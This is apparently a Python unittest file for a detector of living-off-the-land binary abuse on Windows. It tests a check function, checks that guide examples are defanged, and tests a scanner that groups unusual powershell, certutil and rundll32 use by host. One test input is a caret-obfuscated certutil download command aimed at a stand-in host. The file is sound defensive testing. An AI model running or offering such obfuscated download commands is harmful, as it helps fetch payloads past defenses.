import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import lolbins as l  # noqa: E402


class Guide(unittest.TestCase):
    def test_every_example(self):
        for g in l.GUIDE:
            sus = l.check(g["suspicious"].replace("hxxp", "http"))
            self.assertTrue(any(h["matched"] for h in sus["hits"] if h["tool"] == g["name"]), g["name"])
            if not g["benign"].startswith("("):
                ok = l.check(g["benign"])
                self.assertFalse(any(h["matched"] for h in ok["hits"] if h["tool"] == g["name"]), g["name"])

    def test_examples_are_defanged(self):
        for g in l.GUIDE:
            self.assertNotRegex(g["suspicious"] + g["benign"], r"https?://", g["name"])


class Check(unittest.TestCase):
    def test_check(self):
        self.assertEqual(l.check("notepad.exe readme.txt")["level"], "good")
        r = l.check("cmd /c c^e^r^t^u^t^i^l -urlcache -f http://x/y")
        self.assertEqual(r["level"], "bad")
        self.assertNotIn("http://", r["command"])
        with self.assertRaises(ValueError):
            l.check("  ")


class Scan(unittest.TestCase):
    def test_sample(self):
        r = l.scan(l.PE.parse(l.PE.to_csv()))
        unusual = {(g["tool"], g["host"]) for g in r["groups"] if not g["routine"]}
        self.assertEqual(unusual, {("powershell.exe", "admin-jump-01"), ("powershell.exe", "fin-laptop-07"), ("certutil.exe", "fin-laptop-07"), ("rundll32.exe", "fin-laptop-07")})
        self.assertEqual(r["routine"], 1)


if __name__ == "__main__":
    unittest.main()
